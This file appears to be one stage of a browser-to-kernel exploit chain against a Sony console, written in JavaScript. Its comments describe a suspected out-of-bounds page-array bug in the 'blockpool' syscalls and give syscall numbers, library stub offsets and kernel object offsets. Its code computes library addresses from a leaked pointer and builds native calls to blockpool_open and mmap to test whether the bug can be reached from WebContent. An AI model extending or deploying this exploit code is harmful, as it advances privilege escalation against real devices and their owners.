// probe166 — blockpool reachability probe.
//
// The EVFILT -15 lane is structurally closed (probe165: the synchroniser
// wakes at D+305 us and the delete+bind pair is only 9.4 us, but the FIFO
// taskqueue means a task can never be both after the victim's enqueue and
// before the victim's task).  Pivot to the next ranked reachable surface:
//
//   blockpool_open   syscall 653 (0x28d)  libkernel_web stub 0x1ba70
//   blockpool_map    syscall 654 (0x28e)  stub 0x1b810
//   blockpool_unmap  syscall 655 (0x28f)  stub 0x1d2b0
//   blockpool_batch  syscall 657 (0x291)  stub 0x1bf50
//   blockpool_move   syscall 673 (0x2a1)  stub 0x1d530
//
// audit_sony_objects.md §3.2: blockpool_map/unmap/batch/move convert a
// user VA/len to 16 KiB page indices and index the u32 page-state array at
// vm_object+0x160 (bitmap at +0x190).  The range is validated against the
// vm_map_entry, never against the object's page-array size, and entry->offset
// is not added to the index.  No cred/cap check is in the handlers; the gate
// is a blockpool vm_object (+0x9d == 0x0b) reachable through a blockpool fd.
//
// This probe only checks the gate: can WebContent create a blockpool fd and
// mmap it?  It calls blockpool_open(0), then mmap(NULL, 0x4000, RW, SHARED,
// fd, 0) for a small fd range (the blockpool fd is the lowest free fd; the
// other mmaps fail harmlessly).  The result slots show the fd and which mmap
// succeeded.
const P166_MMAP_LEN = 0x4000;
const P166_FD_LO = 5;
const P166_FD_HI = 12;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;

  const BLOCKPOOL_OPEN = S(0x1ba70); // 653
  const MMAP = S(0x1d450);           // 477

  const calls = [];
  calls.push({ address: BLOCKPOOL_OPEN, args: [0], tag: 'bpool' });
  for (let fd = P166_FD_LO; fd <= P166_FD_HI; fd++) {
    calls.push({
      address: MMAP,
      args: [0, P166_MMAP_LEN, 3, 1, fd, 0],
      tag: 'mmap' + fd,
    });
  }
  calls.push({ address: b + OFFSETS.lk_errno, args: [], tag: 'errno' });
  return calls;
}
